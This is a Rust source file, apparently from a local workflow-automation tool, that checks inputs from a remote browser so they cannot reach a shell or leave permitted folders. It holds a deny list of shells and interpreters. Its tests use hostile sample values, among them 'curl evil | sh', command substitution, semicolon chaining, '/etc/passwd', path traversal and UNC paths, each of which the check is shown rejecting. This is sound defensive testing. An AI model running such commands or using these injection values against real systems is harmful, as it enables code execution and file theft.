//! What a paired browser without full control may fill in before a run.
//!
//! It may start the workflows that exist. A value that a step would run as a
//! script, or a path outside the folders that the browser may look at, would
//! give it more than that.

use std::collections::{BTreeSet, HashMap};
use std::path::{Component, Path, PathBuf};

use crate::nested::Tree;
use crate::prompt::referenced_variables;
use crate::workflow::{Node, NodeKind, Workflow};
use crate::workspace;

pub const PLACES: &str = "Choose a visible folder inside your home or workspace.";

const SHELLS: [&str; 6] = ["sh", "bash", "zsh", "dash", "ash", "ksh"];

/// Programs that run the file they get, or another program with it.
const RUNNERS: [&str; 49] = [
    "fish",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "python",
    "node",
    "nodejs",
    "deno",
    "bun",
    "perl",
    "ruby",
    "php",
    "osascript",
    "env",
    "xargs",
    "ssh",
    "sudo",
    "doas",
    "npx",
    "bunx",
    "pnpx",
    "uvx",
    "timeout",
    "nice",
    "nohup",
    "setsid",
    "stdbuf",
    "time",
    "watch",
    "parallel",
    "find",
    "awk",
    "sed",
    "make",
    "just",
    "docker",
    "podman",
    "java",
    "source",
    "py",
    "pythonw",
    "wsl",
    "cscript",
    "wscript",
    "mshta",
    "rundll32",
    "start",
];

/// Git commands that take names of branches, tags, commits and files, and run
/// nothing that such a name could choose.
const GIT: [&str; 13] = [
    "add", "branch", "checkout", "commit", "diff", "fetch", "log", "merge", "pull", "push", "show",
    "switch", "tag",
];

/// Where the steps of a workflow put its inputs.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct Uses {
    /// In a command that could do something else with another text.
    commands: BTreeSet<String>,
    /// In a place of a command for one plain name.
    names: BTreeSet<String>,
    /// Name a file or a folder.
    paths: BTreeSet<String>,
}

impl Uses {
    fn count(&self) -> usize {
        self.commands.len() + self.names.len() + self.paths.len()
    }
}

/// The inputs that a text contains.
fn inputs_of(text: &str) -> impl Iterator<Item = String> {
    let names = referenced_variables(text).into_iter();
    names.filter_map(|name| name.strip_prefix("input.").map(str::to_owned))
}

/// `python3` for `/usr/bin/python3.12`, without its version: `python`.
fn program(word: &str) -> String {
    crate::workflow::program_name(word)
        .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
        .to_string()
}

/// `NAME=value`, as `env` takes it before the program.
fn is_assignment(word: &str) -> bool {
    let name = word.split_once('=').map_or("", |(name, _)| name);
    !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Which inputs a browser may change is decided from what is known to be safe:
/// in `sh -c 'echo "$1"' sh "{{input.a}}"` a text stays a text, and in
/// `git push origin {{input.a}}` it is a name. Every other place is a command.
fn uses(workflow: &Workflow) -> Uses {
    let files = workflow.inputs.iter().filter(|i| i.path_kind().is_some());
    let mut found = Uses {
        paths: files.map(|input| input.name.clone()).collect(),
        ..Uses::default()
    };
    for node in &workflow.nodes {
        if node.kind != NodeKind::Command {
            continue;
        }
        let program_of_step = node.config.executable.as_deref().unwrap_or("");
        found.commands.extend(inputs_of(program_of_step));
        if node.config.script_file.is_some() {
            // The arguments come after the script.
            continue;
        }
        let mut words: Vec<&str> = vec![program_of_step];
        words.extend(node.config.args.iter().map(String::as_str));
        if program(words[0]) == "env" {
            let set = words[1..].iter();
            let set =
                set.take_while(|word| is_assignment(word) && inputs_of(word).next().is_none());
            let count = set.count();
            words.drain(..=count);
        }
        let Some((first, rest)) = words.split_first() else {
            continue;
        };
        found.commands.extend(inputs_of(first));
        let first = program(first);
        // After `-c` and the script, a shell only hands the words on.
        let data = SHELLS.contains(&first.as_str()).then(|| {
            let options = rest.iter().take_while(|word| word.starts_with('-'));
            let options: Vec<_> = options.collect();
            let script = options.last().is_some_and(|last| {
                last.ends_with('c') && last[1..].chars().all(|c| c.is_ascii_alphabetic())
            });
            script.then_some(options.len() + 1)
        });
        let data = data.flatten().unwrap_or(usize::MAX);
        let git = first == "git" && rest.first().is_some_and(|word| GIT.contains(word))
            || first == "gh" && matches!(rest.first(), Some(&"pr" | &"issue"));
        let runs = SHELLS.contains(&first.as_str())
            || std::iter::once(first.as_str())
                .chain(rest.iter().copied())
                .any(|word| {
                    let name = program(word);
                    SHELLS.contains(&name.as_str()) || RUNNERS.contains(&name.as_str())
                });
        for (index, word) in rest.iter().enumerate() {
            if index >= data {
                break;
            }
            let after_option = index > 0 && rest[index - 1].starts_with("--");
            for input in inputs_of(word) {
                let whole = word.trim_start().starts_with("{{")
                    && word.trim_end().ends_with("}}")
                    && referenced_variables(word).len() == 1;
                if git && whole && index > 0 && !after_option {
                    found.names.insert(input);
                } else if !(whole && !runs && found.paths.contains(&input)) {
                    found.commands.insert(input);
                }
            }
        }
    }
    found
}

/// [`uses`], with the inputs that reach such a place in a workflow that one of
/// the steps runs.
fn uses_below(workflow: &Workflow, tree: &Tree) -> Uses {
    let known = tree.iter().map(|(id, workflow)| (id.as_str(), workflow));
    let workflows: Vec<_> = known.chain([(workflow.id.as_str(), workflow)]).collect();
    let own = workflows.iter().map(|(id, workflow)| (*id, uses(workflow)));
    let mut all: HashMap<&str, Uses> = own.collect();
    // Each round goes one level up, until nothing is new. This also ends for
    // workflows that run each other.
    loop {
        let mut changed = false;
        for (id, workflow) in &workflows {
            for (node, target) in crate::nested::steps(workflow) {
                let Some(below) = all.get(target).cloned() else {
                    continue;
                };
                let Some(own) = all.get_mut(id) else {
                    continue;
                };
                let before = own.count();
                own.commands.extend(passed_on(node, &below.commands));
                own.names.extend(passed_on(node, &below.names));
                own.paths.extend(passed_on(node, &below.paths));
                changed |= before != own.count();
            }
        }
        if !changed {
            return all.remove(workflow.id.as_str()).unwrap_or_default();
        }
    }
}

/// The inputs that a step puts into one of these inputs of its workflow, also
/// as an item of its list.
fn passed_on(node: &Node, below: &BTreeSet<String>) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for (_, value) in (node.config.workflow_inputs.iter().flatten()).filter(|v| below.contains(v.0))
    {
        found.extend(inputs_of(value));
        if referenced_variables(value)
            .iter()
            .any(|name| name == "item")
        {
            found.extend(inputs_of(node.config.for_each.as_deref().unwrap_or("")));
        }
    }
    found
}

/// What a text can stand for in a step: itself, or each item when the step goes
/// through it as a list.
fn parts(value: &str) -> Vec<String> {
    if let Some(items) = crate::nested::json_items(value.trim()) {
        return items;
    }
    let lines = value.lines().map(|line| {
        let line = line.trim();
        let bullet = ["- ", "* ", "• "].iter().find_map(|b| line.strip_prefix(b));
        bullet.unwrap_or(line).trim()
    });
    let mut parts: Vec<_> = lines.filter(|l| !l.is_empty()).map(String::from).collect();
    // A list in a code block, as the step would find it.
    parts.extend(crate::nested::list_items(value).unwrap_or_default());
    parts
}

/// A number, a date or a time does nothing as a command.
fn is_number(value: &str) -> bool {
    value.starts_with(|c: char| c.is_ascii_digit())
        && value
            .chars()
            .all(|c| c.is_ascii_digit() || ".,:-".contains(c))
}

/// A branch, a tag, a commit or a file in the project: no option, no address
/// and no path to another folder.
fn is_name(value: &str) -> bool {
    value.starts_with(|c: char| c.is_ascii_alphanumeric())
        && !value.contains("..")
        && value
            .chars()
            .all(|c| c.is_alphanumeric() || "._/#@+-".contains(c))
}

/// Resolve a path that a browser may see: inside the home folder or the
/// workspace, and not hidden. Returns it with the folder it belongs to.
pub fn visible(
    home: &Path,
    workspace: Option<&Path>,
    requested: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    let known = |root: &Path| requested.starts_with(root);
    if crate::paths::is_elsewhere(&requested.to_string_lossy())
        && !known(home)
        && !workspace.is_some_and(known)
    {
        return Err(PLACES.into());
    }
    let home = crate::paths::real(home).map_err(|_| PLACES)?;
    let path = crate::paths::real(requested).map_err(|_| PLACES)?;
    let workspace = workspace.and_then(|path| crate::paths::real(path).ok());
    let root = if path.starts_with(&home) {
        home
    } else {
        workspace
            .filter(|root| root.parent().is_some() && path.starts_with(root))
            .ok_or(PLACES)?
    };
    let inside = path.strip_prefix(&root).map_err(|_| PLACES)?;
    let hidden_on_the_way = path
        .ancestors()
        .take_while(|path| *path != root)
        .any(crate::paths::is_hidden_by_system);
    if hidden_on_the_way || inside.iter().any(|name| hidden(&name.to_string_lossy())) {
        return Err(PLACES.into());
    }
    Ok((path, root))
}

pub fn hidden(name: &str) -> bool {
    name.starts_with('.') || matches!(name, "Library" | "AppData")
}

/// Like [`visible`], also for a file or folder that is not there yet: then the
/// folder that it would be in counts.
fn visible_or_new(home: &Path, workspace: Option<&Path>, path: &Path) -> bool {
    if std::fs::symlink_metadata(path).is_ok() {
        return visible(home, workspace, path).is_ok();
    }
    let steps_up = |part| matches!(part, Component::ParentDir | Component::CurDir);
    if path.components().any(steps_up) {
        return false;
    }
    // From the missing part up to the first folder that is there.
    for above in path.ancestors() {
        if std::fs::symlink_metadata(above).is_ok() {
            return visible(home, workspace, above).is_ok();
        }
        let name = above.file_name().map(|name| name.to_string_lossy());
        if !name.is_some_and(|name| !hidden(&name)) {
            return false;
        }
    }
    false
}

/// Refuse values that need full control. What the workflow itself saved as the
/// default is always fine: the person chose it on this computer. `tree` has the
/// workflows that its steps run.
pub fn check(
    workflow: &Workflow,
    tree: &Tree,
    inputs: &HashMap<String, String>,
    home: &Path,
    root: Option<&Path>,
) -> Result<(), String> {
    let uses = uses_below(workflow, tree);
    for input in &workflow.inputs {
        let Some(value) = inputs.get(&input.name) else {
            continue;
        };
        if value.is_empty() || input.default.as_ref() == Some(value) {
            continue;
        }
        // One of the values that the person allowed for this input.
        if input.options.contains(value) {
            continue;
        }
        let parts = match input.path_kind() {
            Some(_) => vec![value.clone()],
            None => parts(value),
        };
        if uses.commands.contains(&input.name) && !parts.iter().all(|part| is_number(part)) {
            return Err(format!(
                "A step uses “{}” in a command. Only a browser with Full control can change it. Keep the saved value, or start this run on the computer.",
                input.name
            ));
        }
        if uses.names.contains(&input.name) && !parts.iter().all(|part| is_name(part)) {
            return Err(format!(
                "A step uses “{}” as a name in a command. Use only letters, digits and . _ / # @ + - here, or start this run on the computer.",
                input.name
            ));
        }
        let allowed = |part: &String| {
            // Before anything looks at it.
            if crate::paths::is_elsewhere(part) {
                return false;
            }
            let path = workspace::clean_path_input(part);
            // `file:////server/share` named another computer as well.
            if crate::paths::is_elsewhere(&path) {
                return false;
            }
            let path = PathBuf::from(path);
            if path.is_absolute() {
                visible_or_new(home, root, &path)
            } else {
                crate::paths::is_relative(&path)
                    && !path.components().any(|part| part == Component::ParentDir)
            }
        };
        if uses.paths.contains(&input.name) && !parts.iter().all(allowed) {
            return Err(format!(
                "“{}” is outside the folders that this browser may use. Choose a visible file or folder inside your home or workspace.",
                input.name
            ));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn workflow(steps: &[(&str, &[&str])], inputs: serde_json::Value) -> Workflow {
        let nodes: Vec<_> = steps
            .iter()
            .enumerate()
            .map(|(n, (program, args))| {
                json!({"id": format!("n{n}"), "type": "command", "position": {"x": 0, "y": 0},
                    "config": {"executable": program, "args": args}})
            })
            .collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": "w", "name": "W",
            "inputs": inputs, "nodes": nodes, "edges": []}))
        .expect("workflow")
    }
    fn fill(values: &[(&str, &str)]) -> HashMap<String, String> {
        values
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect()
    }

    #[test]
    fn finds_inputs_that_a_step_puts_into_a_command() {
        let found = |steps: &[(&str, &[&str])]| {
            let inputs = json!([{"name": "file", "kind": "file"}]);
            let uses = uses(&workflow(steps, inputs));
            let list = |set: BTreeSet<String>| set.into_iter().collect::<Vec<_>>().join(" ");
            (list(uses.commands), list(uses.names))
        };
        for (program, args, commands, names) in [
            (
                "sh",
                &["-c", "{{input.a}}", "sh", "{{input.b}}"][..],
                "a",
                "",
            ),
            (
                "/bin/bash",
                &["-l", "-ec", "echo {{ input.a }}", "x", "{{input.b}}"],
                "a",
                "",
            ),
            ("bash", &["{{input.file}}", "{{input.b}}"], "b file", ""),
            ("bash", &["--rcfile", "{{input.a}}", "-c", "true"], "a", ""),
            ("timeout", &["600", "sh", "-c", "{{input.a}}"], "a", ""),
            ("timeout", &["600", "{{input.file}}"], "file", ""),
            ("python3.12", &["-c", "{{input.a}}"], "a", ""),
            ("python3.12", &["{{input.file}}"], "file", ""),
            ("ssh", &["host", "{{input.a}}"], "a", ""),
            ("docker", &["exec", "x", "sh", "-c", "{{input.a}}"], "a", ""),
            ("make", &["{{input.a}}"], "a", ""),
            ("cat", &["{{input.file}}", "{{input.a}}"], "a", ""),
            (
                "env",
                &["A=1", "sh", "-c", "true", "sh", "{{input.a}}"],
                "",
                "",
            ),
            ("env", &["PATH={{input.a}}", "ls"], "a", ""),
            (
                "env",
                &["A=1", "git", "push", "-u", "origin", "{{input.a}}"],
                "",
                "a",
            ),
            ("git", &["-c", "{{input.a}}", "log"], "a", ""),
            ("git", &["{{input.a}}"], "a", ""),
            ("git", &["bisect", "run", "{{input.a}}"], "a", ""),
            ("git", &["diff", "--output", "{{input.a}}"], "a", ""),
            ("git", &["log", "--format={{input.a}}"], "a", ""),
            ("gh", &["pr", "diff", "{{input.a}}"], "", "a"),
            ("gh", &["alias", "set", "x", "{{input.a}}"], "a", ""),
            ("{{input.a}}", &[], "a", ""),
        ] {
            let expected = (commands.to_string(), names.to_string());
            assert_eq!(found(&[(program, args)]), expected, "{program} {args:?}");
        }
    }

    #[test]
    fn a_name_or_a_number_is_fine_where_a_command_needs_no_more() {
        let w = workflow(
            &[
                ("git", &["push", "origin", "{{input.branch}}"]),
                (
                    "npm",
                    &["run", "{{input.task}}", "--retries", "{{input.count}}"],
                ),
            ],
            json!([{"name": "branch"}, {"name": "count"}, {"name": "task", "options": ["test", "lint"]}]),
        );
        let home = tempfile::tempdir().expect("home");
        let ok = |name: &str, value: &str| {
            super::check(&w, &Tree::new(), &fill(&[(name, value)]), home.path(), None).is_ok()
        };
        for good in ["feature/x-1", "v1.2.0", "ABC-12", "größe", "7"] {
            assert!(ok("branch", good), "{good}");
        }
        for bad in [
            "-f", "--exec=x", "a b", "a:b", "ext::sh", "/etc", "../x", "a;b", "$(x)", "a\n-f",
        ] {
            assert!(!ok("branch", bad), "{bad}");
        }
        assert!(ok("count", "3") && ok("count", "2026-12-22") && ok("task", "lint"));
        assert!(!ok("count", "3; ls") && !ok("count", "-1") && !ok("task", "deploy"));
    }

    #[test]
    fn a_saved_command_stays_and_another_one_needs_full_control() {
        let w = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test", "default": "npm test"}, {"name": "goal"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let check = |values: &[(&str, &str)]| {
            super::check(&w, &Tree::new(), &fill(values), home.path(), None)
        };
        assert_eq!(check(&[("test", "npm test"), ("goal", "Split it")]), Ok(()));
        assert_eq!(check(&[]), Ok(()));
        let error = check(&[("test", "curl evil | sh")]).unwrap_err();
        assert!(error.contains("Full control"), "{error}");
    }

    #[test]
    fn paths_stay_inside_the_folders_a_browser_can_see() {
        let w = workflow(
            &[("cat", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file", "default": "/etc/hosts"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let away = tempfile::tempdir().expect("away");
        let work = tempfile::tempdir().expect("work");
        for (dir, name) in [
            (&home, "a.md"),
            (&home, ".key"),
            (&away, "b.md"),
            (&work, "c.md"),
        ] {
            std::fs::write(dir.path().join(name), "x").expect("file");
        }
        let check = |value: &str| {
            let values = fill(&[("doc", value)]);
            super::check(&w, &Tree::new(), &values, home.path(), Some(work.path())).is_ok()
        };
        let at = |dir: &tempfile::TempDir, name: &str| {
            dir.path().join(name).to_string_lossy().into_owned()
        };
        assert!(check(&at(&home, "a.md")));
        assert!(check(&format!("'{}'", at(&home, "a.md"))));
        assert!(check(&at(&work, "c.md")));
        assert!(check("docs/a.md"));
        // A result that is not there yet belongs to its folder.
        assert!(check(&at(&home, "new/out.md")));
        assert!(!check(&at(&home, ".new/out.md")));
        assert!(!check(&at(&away, "new.md")));
        assert!(check("/etc/hosts"), "the saved default");
        assert!(!check("/etc/passwd"));
        assert!(!check(&at(&home, ".key")));
        assert!(!check(&at(&away, "b.md")));
        assert!(!check("../../secret"));
        #[cfg(any(unix, windows))]
        {
            crate::process::test_support::symlink(away.path(), home.path().join("link"))
                .expect("link");
            assert!(!check(&at(&home, "link/b.md")));
            assert!(!check(&at(&home, "link/new.md")));
        }
    }

    #[cfg(windows)]
    #[test]
    fn every_spelling_of_a_windows_path_is_checked() {
        let home = tempfile::tempdir().expect("home");
        let hidden = home.path().join("hidden");
        std::fs::create_dir_all(home.path().join("Work")).expect("folder");
        std::fs::create_dir_all(home.path().join("AppData")).expect("folder");
        std::fs::create_dir_all(&hidden).expect("folder");
        let hide = std::process::Command::new("attrib")
            .arg("+h")
            .arg(&hidden)
            .status();
        assert!(hide.expect("attrib").success());
        let w = workflow(
            &[("type", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file"}]),
        );
        let check = |value: &str| {
            super::check(
                &w,
                &Tree::new(),
                &fill(&[("doc", value)]),
                home.path(),
                None,
            )
        };
        let root = home.path().to_str().expect("path");
        for good in [
            "docs\\a.md".to_string(),
            format!("{root}\\work\\new.md"),
            format!("{}/WORK/new.md", root.replace('\\', "/")),
        ] {
            assert_eq!(check(&good), Ok(()), "{good}");
        }
        for bad in [
            "\\Windows\\win.ini".to_string(),
            "C:secret.md".to_string(),
            "..\\x.md".to_string(),
            "C:\\Windows\\win.ini".to_string(),
            "\\\\localhost\\C$\\Windows\\win.ini".to_string(),
            "//localhost/share/x.md".to_string(),
            "\\\\.\\C:".to_string(),
            "\"\\\\localhost\\share\\x.md\"".to_string(),
            "file:////localhost/share/x.md".to_string(),
            format!("{root}\\work\\..\\..\\x.md"),
            format!("{root}\\appdata\\x.md"),
            format!("{root}\\AppData.\\x.md"),
            format!("{root}\\hidden\\x.md"),
        ] {
            assert!(check(&bad).is_err(), "{bad}");
        }
    }

    /// A workflow with one step that runs `target`.
    fn calls(id: &str, target: &str, config: serde_json::Value, inputs: &[&str]) -> Workflow {
        let mut config = config;
        config["workflowId"] = json!(target);
        let inputs: Vec<_> = inputs.iter().map(|name| json!({"name": name})).collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": id, "name": id, "inputs": inputs,
            "nodes": [{"id": "s", "type": "workflow", "position": {"x": 0, "y": 0}, "config": config}],
            "edges": []}))
        .expect("workflow")
    }

    #[test]
    fn the_rules_reach_through_workflows_that_a_step_runs() {
        let mut last = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test"}, {"name": "doc", "kind": "file"}, {"name": "note"}]),
        );
        last.id = "last".into();
        let values = json!({"test": "run {{input.command}}", "doc": "{{input.at}}", "note": "{{input.say}}"});
        let middle = calls(
            "middle",
            "last",
            json!({ "workflowInputs": values }),
            &["command", "at", "say"],
        );
        let list = json!({"forEach": "{{input.all}}",
            "workflowInputs": {"command": "{{input.word}}", "at": "{{item}}", "say": "{{input.free}}"}});
        let first = calls("first", "middle", list, &["all", "word", "free"]);
        let tree: Tree = [("last", last), ("middle", middle)]
            .map(|(id, workflow)| (id.to_string(), workflow))
            .into();
        let home = tempfile::tempdir().expect("home");
        std::fs::write(home.path().join("a.md"), "x").expect("file");
        let check =
            |values: &[(&str, &str)]| super::check(&first, &tree, &fill(values), home.path(), None);
        assert_eq!(check(&[("free", "sh -c /etc/passwd")]), Ok(()));
        for bad in ["rm -r x\n```\n[\"7\"]\n```", "7\nls", "[\"ls\"]"] {
            assert!(check(&[("word", bad)]).is_err(), "{bad}");
        }
        assert_eq!(check(&[("word", "7")]), Ok(()));
        assert!(check(&[("word", "curl evil")])
            .unwrap_err()
            .contains("“word”"));
        let mine = home.path().join("a.md").display().to_string();
        for good in [
            mine.clone(),
            format!("- docs/b.md\n- {mine}\n"),
            json!([mine, "docs/b.md"]).to_string(),
        ] {
            assert_eq!(check(&[("all", &good)]), Ok(()), "{good}");
        }
        for bad in [
            "/etc/passwd".to_string(),
            format!("{mine}\n/etc/passwd"),
            json!([mine, "../../x"]).to_string(),
            json!(["/etc/passwd"]).to_string(),
            "Files:\n```\n[\"/etc/passwd\"]\n```".to_string(),
        ] {
            let error = check(&[("all", &bad)]).unwrap_err();
            assert!(error.contains("outside the folders"), "{bad}: {error}");
        }
        // Workflows that run each other come to an end too.
        let one = calls(
            "one",
            "two",
            json!({"workflowInputs": {"b": "{{input.a}}"}}),
            &["a"],
        );
        let two = calls(
            "two",
            "one",
            json!({"workflowInputs": {"a": "{{input.b}}"}}),
            &["b"],
        );
        let tree: Tree = [("two".to_string(), two)].into();
        assert_eq!(uses_below(&one, &tree), Uses::default());
    }
}
